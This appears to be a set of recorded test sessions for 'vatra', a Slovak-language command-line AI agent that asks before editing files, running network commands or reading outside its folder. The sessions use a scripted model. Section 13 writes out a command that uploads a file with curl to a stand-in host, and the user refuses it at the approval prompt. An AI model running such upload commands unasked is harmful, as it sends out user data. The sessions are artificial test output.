## 01-help

```text
$ vatra --help
An agent that works in the current folder and asks before anything leaves it

Usage: vatra [OPTIONS] [TASK] [COMMAND]

Commands:
  approve  Decide about a task that waits for approval
  undo     Take back the newest change
  tasks    List tasks
  stop     Stop all running tasks
  models   List models, run the exam, save or remove a key
  doctor   Check the model, the sandbox, the key store and the journal. Changes nothing
  journal  Check the record of what happened
  help     Print this message or the help of the given subcommand(s)

Arguments:
  [TASK]  What to do, for example: vatra "summarize notes.md". Use - to read it from standard input

Options:
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder<0D>
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help
  -V, --version        Print version

[exit 0, 0.18 s]

$ vatra -h
An agent that works in the current folder and asks before anything leaves it

Usage: vatra [OPTIONS] [TASK] [COMMAND]

Commands:
  approve  Decide about a task that waits for approval
  undo     Take back the newest change
  tasks    List tasks
  stop     Stop all running tasks
  models   List models, run the exam, save or remove a key
  doctor   Check the model, the sandbox, the key store and the journal. Changes nothing
  journal  Check the record of what happened
  help     Print this message or the help of the given subcommand(s)

Arguments:
  [TASK]  What to do, for example: vatra "summarize notes.md". Use - to read it from standard input

Options:
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder<0D>
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help
  -V, --version        Print version

[exit 0, 0.14 s]

$ vatra models --help
List models, run the exam, save or remove a key

Usage: vatra models [OPTIONS]

Options:
      --exam               Test the model and give it a grade
      --key <PROVIDER>     Save the key of a provider (anthropic). It is asked for and not shown
      --forget <PROVIDER>  Remove the saved key of a provider
      --model <MODEL>      local, anthropic or anthropic:<id>
      --port <PORT>        Port of a model engine on this computer. Without it, Vatra looks for one
      --json               One JSON object per line on standard output
  -q, --quiet              Only approvals, errors and the result
  -v, --verbose            Also finished steps and the folder
      --plain              No bell. Vatra never uses colour or redraws
      --lang <LANG>        [possible values: sk, cs, en]
  -h, --help               Print help

[exit 0, 0.19 s]

$ vatra undo --help
Take back the newest change

Usage: vatra undo [OPTIONS]

Options:
      --force          Also files that changed since. They are saved first
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help

[exit 0, 0.21 s]

$ vatra approve --help
Decide about a task that waits for approval

Usage: vatra approve [OPTIONS] [ID]

Arguments:
  [ID]  

Options:
      --model <MODEL>  local, anthropic or anthropic:<id>
      --port <PORT>    Port of a model engine on this computer. Without it, Vatra looks for one
      --json           One JSON object per line on standard output
  -q, --quiet          Only approvals, errors and the result
  -v, --verbose        Also finished steps and the folder
      --plain          No bell. Vatra never uses colour or redraws
      --lang <LANG>    [possible values: sk, cs, en]
  -h, --help           Print help

[exit 0, 0.13 s]

$ vatra --version
vatra 0.1.0

[exit 0, 0.1 s]
```

## 02-usage-errors

```text
$ vatra --bogus
error: unexpected argument '--bogus' found

  tip: to pass '--bogus' as a value, use '-- --bogus'

Usage: vatra [OPTIONS] [TASK] [COMMAND]

For more information, try '--help'.

[exit 64, 0.25 s]

$ vatra --model gpt x
error: invalid value 'gpt' for '--model <MODEL>': use local, anthropic or anthropic:<id>

For more information, try '--help'.

[exit 64, 0.25 s]

$ vatra -q -v x
error: the argument '--quiet' cannot be used with '--verbose'

Usage: vatra --quiet <TASK>

For more information, try '--help'.

[exit 64, 0.24 s]

$ vatra x tasks
Chyba: Zadajte úlohu alebo príkaz, nie oboje.

[exit 64, 0.15 s]

$ vatra ''
Chyba: Úloha je prázdna.

[exit 64, 0.21 s]

$ vatra --key invented-123
Kľúč sa nikdy nepíše do príkazového riadka. Použite: vatra models --key anthropic

[exit 64, 0.18 s]

$ vatra --lang de x
error: invalid value 'de' for '--lang <LANG>'
  [possible values: sk, cs, en]

For more information, try '--help'.

[exit 64, 0.24 s]

$ vatra undoo
Chyba: V tomto počítači nebeží žiadny model. Spustite llama-server a skúste to znova.

[exit 1, 0.11 s]
```

## 03-first-start-no-model

```text
$ vatra 'do it'
Chyba: V tomto počítači nebeží žiadny model. Spustite llama-server a skúste to znova.

[exit 1, 0.33 s]

$ vatra
Napíšte úlohu a stlačte Enter. Prázdny riadok ukončí program. Každá úloha začína odznova.
>>> keys 'hello\n' at 0.1 s
hello
Chyba: V tomto počítači nebeží žiadny model. Spustite llama-server a skúste to znova.
Napíšte úlohu a stlačte Enter. Prázdny riadok ukončí program. Každá úloha začína odznova.
>>> keys '\n' at 0.2 s


[exit 1, 0.16 s]

$ vatra doctor
Model: V tomto počítači nebeží žiadny model. Spustite llama-server a skúste to znova.
Izolácia: funguje. Príkazy bežia oddelene.
Úložisko kľúčov: systémové úložisko kľúčov sa nedá použiť: it did not answer as expected
Denník: zatiaľ žiadny

[exit 1, 0.99 s]

$ vatra models
V tomto počítači nebeží žiadny model. Spustite llama-server a skúste to znova.
systémové úložisko kľúčov sa nedá použiť: it did not answer as expected

[exit 0, 0.1 s]
```

## 04-port-closed

```text
$ vatra --port 1 'do it'
Chyba: model nie je dostupný: error sending request

[exit 1, 0.19 s]

$ vatra --model anthropic 'do it'
Chyba: model nie je dostupný: the key store of the system cannot be used: it did not answer as expected

[exit 1, 0.23 s]

$ vatra --model anthropic --port 1 'do it'
Chyba: Voľba --port platí len pre model v tomto počítači.

[exit 1, 0.13 s]
```

## 05-normal-task

```text
$ vatra 'do it'
Model: scripted
Čítanie notes.md
odpoveď: It is a meeting.
odpoveď: The budget is 40 euro.
Hotovo.

[exit 0, 0.68 s]
```

## 06-long-answer

```text
$ vatra 'do it'
Model: scripted
odpoveď: The meeting was about the budget.
odpoveď: The budget is 40 euro, e.g. for food.
odpoveď: Three points follow:
odpoveď: 1.
odpoveď: Book the room.
odpoveď: 2.
odpoveď: Send the invitation.
odpoveď: 3.
odpoveď: Bring 2.5 kg of coffee.
odpoveď: ` ` `
odpoveď: cp notes.md notes.bak
odpoveď: ` ` `

~~ 2.1 s with no output ~~
odpoveď: This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no
odpoveď: full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on This part has no full stop and keeps going on and on
odpoveď: That is all.
Hotovo.

[exit 0, 4.39 s]
```

## 07-bare-prompt

```text
$ vatra
Napíšte úlohu a stlačte Enter. Prázdny riadok ukončí program. Každá úloha začína odznova.
>>> keys 'sumarize\x7f\x7f\x7f\x7fmarize notes.md\n' at 0.2 s
sumarize<08> <08><08> <08><08> <08><08> <08>marize notes.md
Model: scripted
odpoveď: First.
Hotovo.
Napíšte úlohu a stlačte Enter. Prázdny riadok ukončí program. Každá úloha začína odznova.
>>> keys 'again\n' at 0.6 s
again
Model: scripted
odpoveď: Second.
Hotovo.
Napíšte úlohu a stlačte Enter. Prázdny riadok ukončí program. Každá úloha začína odznova.
>>> keys '\n' at 1.0 s


[exit 0, 0.97 s]
```

## 08-slow-model

```text
$ vatra 'do it'
Model: scripted

~~ 30.0 s with no output ~~
Stále pracujem.

~~ 30.1 s with no output ~~
Stále pracujem.

~~ 4.9 s with no output ~~
odpoveď: Here at last.
Hotovo.

[exit 0, 65.58 s]
```

## 09-slow-stream

```text
$ vatra 'do it'
Model: scripted

~~ 2.0 s with no output ~~
odpoveď: The answer starts and then

~~ 5.0 s with no output ~~
odpoveď: pauses for a while

~~ 30.1 s with no output ~~
Stále pracujem.

~~ 3.0 s with no output ~~
odpoveď: and ends here.
Hotovo.

[exit 0, 40.55 s]
```

## 10-approve-edit

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.7 s
áno
Schválené.
Úprava .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 0.86 s]
```

## 11-approve-edit-multiline

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 6, odstránené: 1
Odstráni: export PORT=80
Pridá, riadok 1 z 6: export PORT=443
Pridá, riadok 2 z 6: export HOST=a.invalid
Pridá, riadok 3 z 6: 
Pridá, riadok 4 z 6: if true; then
Pridá, riadok 5 z 6: [8 medzier]echo ready
Pridá, riadok 6 z 6: fi
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'viac\n' at 1.0 s
viac
Súbor: WORK/.envrc
Odstráni: export PORT=80
Pridá, riadok 1 z 6: export PORT=443
Pridá, riadok 2 z 6: export HOST=a.invalid
Pridá, riadok 3 z 6: 
Pridá, riadok 4 z 6: if true; then
Pridá, riadok 5 z 6: [8 medzier]echo ready
Pridá, riadok 6 z 6: fi
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 1.3 s
áno
Schválené.
Úprava .envrc, pridané riadky: 6, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 1.49 s]
```

## 12-approve-command

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce spustiť príkaz.
Príkaz: curl -s https://example.invalid/status
Priečinok: WORK
Komu: example.invalid, port 443
Odíde: všetko, čo príkaz vie prečítať v tomto priečinku
Prečo sa pýtame: potrebuje sieť
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: nie
Napíšte spustiť, nie alebo viac. Potom stlačte Enter.
>>> keys 'spustiť\n' at 0.5 s
spustiť
Schválené.
Spustenie curl -s https://example.invalid/status
Nepodarilo sa: Spustenie curl -s https://example.invalid/status
odpoveď: Done.
Hotovo.

[exit 0, 2.52 s]
```

## 13-approve-long-command

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce spustiť príkaz.
Príkaz: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-0 [... 375 znakov sa neukazuje ...] m-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Priečinok: WORK
Komu: example.invalid, port 443
Odíde: všetko, čo príkaz vie prečítať v tomto priečinku
Prečo sa pýtame: potrebuje sieť
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: nie
Nevidno všetko. Napíšte viac a zobrazí sa celé. Skôr sa to nedá schváliť.
Napíšte nie alebo viac. Potom stlačte Enter.
>>> keys 'spustiť\n' at 0.5 s
spustiť
Nepotvrdené. Najprv napíšte viac.
Napíšte nie alebo viac. Potom stlačte Enter.
>>> keys 'viac\n' at 0.8 s
viac
Príkaz, riadok 1 z 2: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item
Príkaz, riadok 2 z 2: -054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Priečinok: WORK
Komu: example.invalid, port 443
Napíšte spustiť, nie alebo viac. Potom stlačte Enter.
>>> keys 'nie\n' at 1.2 s
nie
Zamietnuté.
Zakázané: Spustenie printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item-054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload. Dôvod: povedali ste nie.
odpoveď: Done.
Koniec. Jeden krok ste zamietli.

[exit 3, 1.33 s]
```

## 14-approve-outside-read

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce čítať súbor mimo priečinka.
Súbor: TOP/other.txt
Odíde: nič neopustí počítač
Prečo sa pýtame: súbor je mimo priečinka
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.9 s
áno
Schválené.
Čítanie TOP/other.txt
odpoveď: Done.
Hotovo.

[exit 0, 1.04 s]
```

## 15-mistyped

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys '\n' at 0.8 s

Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'yse\n' at 1.1 s
yse
Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'y\n' at 1.5 s
y
Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno.\n' at 1.8 s
áno.
Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys '"áno"\n' at 2.1 s
"áno"
Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'yes\n' at 2.4 s
yes
Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys '  ÁNO  \n' at 2.7 s
  ÁNO  
Schválené.
Úprava .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 3.14 s]
```

## 16-no-diacritics

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'ano\n' at 0.8 s
ano
Schválené.
Úprava .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 1.04 s]
```

## 17-nfd-input

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.9 s
áno
Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'nie\n' at 1.3 s
nie
Zamietnuté.
Zakázané: Úprava .envrc, pridané riadky: 1, odstránené: 1. Dôvod: povedali ste nie.
odpoveď: Done.
Koniec. Jeden krok ste zamietli.

[exit 3, 1.34 s]
```

## 18-verb-without-diacritics

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce spustiť príkaz.
Príkaz: curl -s https://example.invalid/status
Priečinok: WORK
Komu: example.invalid, port 443
Odíde: všetko, čo príkaz vie prečítať v tomto priečinku
Prečo sa pýtame: potrebuje sieť
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: nie
Napíšte spustiť, nie alebo viac. Potom stlačte Enter.
>>> keys 'spustit\n' at 0.6 s
spustit
Nepotvrdené.
Napíšte spustiť, nie alebo viac. Potom stlačte Enter.
>>> keys 'nie\n' at 0.9 s
nie
Zamietnuté.
Zakázané: Spustenie curl -s https://example.invalid/status. Dôvod: povedali ste nie.
odpoveď: Done.
Koniec. Jeden krok ste zamietli.

[exit 3, 1.03 s]
```

## 19-refuse

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'nie\n' at 0.8 s
nie
Zamietnuté.
Zakázané: Úprava .envrc, pridané riadky: 1, odstránené: 1. Dôvod: povedali ste nie.
odpoveď: I did not change anything.
Koniec. Jeden krok ste zamietli.

[exit 3, 0.94 s]
```

## 20-ctrl-d-at-approval

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys '\x04' at 0.8 s
^D<08><08>Bez odpovede. Zamietnuté.
Zakázané: Úprava .envrc, pridané riadky: 1, odstránené: 1. Dôvod: povedali ste nie.
odpoveď: Done.
Koniec. Jeden krok ste zamietli.

[exit 3, 0.93 s]
```

## 21-ctrl-c-approval

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys '\x03' at 0.7 s
^CBez odpovede. Zamietnuté.
Zastavené.

[exit 130, 0.82 s]
```

## 22-ctrl-c-bare-prompt

```text
$ vatra
Napíšte úlohu a stlačte Enter. Prázdny riadok ukončí program. Každá úloha začína odznova.
>>> keys '\x03' at 0.4 s
^C
[exit 130, 0.44 s]
```

## 23-ctrl-c-model-wait

```text
$ vatra 'do it'
Model: scripted
>>> keys '\x03' at 2.0 s
^CZastavené.

[exit 130, 2.22 s]
```

## 24-ctrl-c-streaming

```text
$ vatra 'do it'
Model: scripted
odpoveď: One sentence.
>>> keys '\x03' at 0.8 s
^Codpoveď: Half of the next
Zastavené.

[exit 130, 0.99 s]
```

## 25-ctrl-c-command

```text
$ vatra 'do it'
Model: scripted
Spustenie sleep 20
>>> keys '\x03' at 3.0 s
^CNepodarilo sa: Spustenie sleep 20
Zastavené.

[exit 130, 3.25 s]
```

## 26-pipe-and-approve-later

```text
$ vatra 'do it'  (no terminal)
[stderr] Model: scripted
[stderr] Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Tu nemá kto odpovedať, preto sa nič nespravilo.
Rozhodnite v termináli príkazom: vatra approve 1a2c8d41bcd-242e-0

[exit 2, 0.44 s]

$ vatra tasks
Úloha 1a2c8d41bcd-242e-0: čaká na schválenie. Začiatok 2026-12-30 21:21 UTC. do it

[exit 0, 0.22 s]

$ vatra approve  (no terminal)
[stderr] Na schválenie treba terminál. Spustite v termináli: vatra approve

[exit 2, 0.26 s]

$ vatra approve 99999
Chyba: taká úloha neexistuje

[exit 1, 0.55 s]

$ vatra approve
Model: scripted
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'nie\n' at 0.7 s
nie
Zamietnuté.
Zakázané: Úprava .envrc, pridané riadky: 1, odstránené: 1. Dôvod: povedali ste nie.
odpoveď: Done.
Koniec. Jeden krok ste zamietli.

[exit 3, 0.83 s]

$ vatra approve
Chyba: Žiadna úloha nečaká na schválenie.

[exit 1, 0.24 s]
```

## 27-undo

```text
$ vatra undo
Chyba: nie je čo vrátiť

[exit 1, 0.29 s]

$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.3 s
áno
Schválené.
Úprava .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Changed.
Hotovo.

[exit 0, 0.47 s]

$ vatra undo
Obnovené: .envrc

[exit 0, 0.46 s]

$ vatra undo
Chyba: nie je čo vrátiť

[exit 1, 0.34 s]
```

## 28-undo-changed-since

```text
$ vatra 'do it'
Model: scripted
Úprava notes.md, pridané riadky: 1, odstránené: 1
odpoveď: Changed.
Hotovo.

[exit 0, 0.5 s]

$ echo more >> notes.md

$ vatra undo
Chyba: tieto súbory sa medzitým zmenili, nič sa nevrátilo: notes.md
Ak chcete tieto súbory uložiť a aj tak obnoviť, spustite: vatra undo --force

[exit 1, 0.45 s]

$ vatra undo --force
Obnovené: notes.md

[exit 0, 0.74 s]
```

## 29-tasks-stop-journal

```text
$ vatra tasks
Nie sú žiadne úlohy.

[exit 0, 0.23 s]

$ vatra journal verify
Denník je celý. Hlava: 0000000000000000000000000000000000000000000000000000000000000000

[exit 0, 0.23 s]

$ vatra 'summarize notes.md'
Model: scripted
odpoveď: Short.
Hotovo.

[exit 0, 0.6 s]

$ vatra 'read the other file and tell me everything about it, please, in as much detail as you can manage today'  (no terminal)
[stderr] Model: scripted
[stderr] Treba schválenie.
Vatra chce čítať súbor mimo priečinka.
Súbor: TOP/other.txt
Odíde: nič neopustí počítač
Prečo sa pýtame: súbor je mimo priečinka
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno
Tu nemá kto odpovedať, preto sa nič nespravilo.
Rozhodnite v termináli príkazom: vatra approve 1a2c8d421ce-2478-0

[exit 2, 0.6 s]

$ vatra tasks
Úloha 1a2c8d421ce-2478-0: čaká na schválenie. Začiatok 2026-12-30 21:21 UTC. read the other file and tell me everything about it, please, in as much detail as you can manage tod...
Úloha 1a2c8d41fa3-245c-0: hotová. Začiatok 2026-12-30 21:21 UTC. summarize notes.md

[exit 0, 0.29 s]

$ vatra stop
Zastavené úlohy: 0

[exit 0, 0.34 s]

$ vatra journal verify
Denník je celý. Hlava: 9241a96ee4580fb4c55fb5596b3f87c12dd8b538d85f4e3ff91e5d29d235f0af

[exit 0, 0.3 s]

$ vatra journal verify --head 00
Chyba: chýba koniec denníka

[exit 1, 0.26 s]
```

## 30-doctor-models

```text
$ vatra doctor
Model: Model v tomto počítači: scripted (llama-server)
Izolácia: funguje. Príkazy bežia oddelene.
Úložisko kľúčov: systémové úložisko kľúčov sa nedá použiť: it did not answer as expected
Denník: zatiaľ žiadny

[exit 0, 1.11 s]

$ vatra models
Model v tomto počítači: scripted (llama-server)
Veľkosť kontextu v tokenoch: 8192
Skúška: nerobil ju. Model pracuje so známkou B.
systémové úložisko kľúčov sa nedá použiť: it did not answer as expected

[exit 0, 0.48 s]

$ vatra models --key openai
Chyba: Podporovaný je len poskytovateľ anthropic.

[exit 1, 0.13 s]

$ vatra models --forget openai
Chyba: Podporovaný je len poskytovateľ anthropic.

[exit 1, 0.1 s]

$ vatra models --key anthropic  (no terminal)
[stderr] Chyba: Toto potrebuje terminál. Úlohu cez rúru zadáte príkazom: vatra -

[exit 64, 0.1 s]
```

## 31-exam

```text
$ vatra models --exam
Hotové testy skúšky: 1
Hotové testy skúšky: 2
Hotové testy skúšky: 3
Hotové testy skúšky: 4
Hotové testy skúšky: 5
Hotové testy skúšky: 6
Hotové testy skúšky: 7
Hotové testy skúšky: 8
Hotové testy skúšky: 9
Hotové testy skúšky: 10
Hotové testy skúšky: 11
Hotové testy skúšky: 12
Hotové testy skúšky: 13
Hotové testy skúšky: 14
Hotové testy skúšky: 15
Hotové testy skúšky: 16
Hotové testy skúšky: 17
Hotové testy skúšky: 18
Hotové testy skúšky: 19
Hotové testy skúšky: 20
Hotové testy skúšky: 21
Hotové testy skúšky: 22
Hotové testy skúšky: 23
Hotové testy skúšky: 24
Známka zo skúšky C. Úspešné testy: 0 z 24.

[exit 0, 0.52 s]

$ vatra models
Model v tomto počítači: scripted (llama-server)
Veľkosť kontextu v tokenoch: 8192
Známka zo skúšky C. Úspešné testy: 0 z 24.
systémové úložisko kľúčov sa nedá použiť: it did not answer as expected

[exit 0, 0.32 s]
```

## 32-limit-steps

```text
$ vatra 'do it'
Model: scripted
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Poznámka: Využitých je 80 percent limitu: počet krokov.
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Hľadanie v 
Chyba: úloha dosiahla limit: počet krokov

[exit 1, 2.93 s]
```

## 33-repeating

```text
$ vatra 'do it'
Model: scripted
Čítanie notes.md
Čítanie notes.md
Chyba: model stále žiada to isté

[exit 1, 0.83 s]
```

## 34-loading

```text
$ vatra 'do it'
Model: scripted
Chyba: model sa ešte načítava. Skúste to o chvíľu.

[exit 1, 0.78 s]
```

## 35-busy-1s

```text
$ vatra 'do it'
Model: scripted
Chyba: priveľa požiadaviek. Skúste to o 1 sekundu.

[exit 1, 0.75 s]
```

## 36-busy-3s

```text
$ vatra 'do it'
Model: scripted
Chyba: priveľa požiadaviek. Skúste to o 3 sekundy.

[exit 1, 0.67 s]
```

## 37-busy-25s

```text
$ vatra 'do it'
Model: scripted
Chyba: priveľa požiadaviek. Skúste to o 25 sekúnd.

[exit 1, 0.69 s]
```

## 38-busy

```text
$ vatra 'do it'
Model: scripted
Chyba: priveľa požiadaviek. Skúste to neskôr.

[exit 1, 0.79 s]
```

## 39-unauthorized

```text
$ vatra 'do it'
Model: scripted
Chyba: kľúč chýba alebo nebol prijatý. Uložte ho príkazom: vatra models --key anthropic

[exit 1, 1.14 s]
```

## 40-server-error

```text
$ vatra 'do it'
Model: scripted
Chyba: odpoveď sa nedala prečítať: status 500

[exit 1, 0.66 s]
```

## 41-garbage

```text
$ vatra 'do it'
Model: scripted
Chyba: odpoveď sa nedala prečítať: the engine sent data that is not valid

[exit 1, 0.74 s]
```

## 42-cut-off

```text
$ vatra 'do it'
Model: scripted
odpoveď: Half a sent
Chyba: odpoveď sa prerušila

[exit 1, 0.68 s]
```

## 43-too-long

```text
$ vatra 'do it'
Model: scripted
Chyba: rozhovor je pre tento model pridlhý

[exit 1, 0.68 s]
```

## 44-answer-too-long

```text
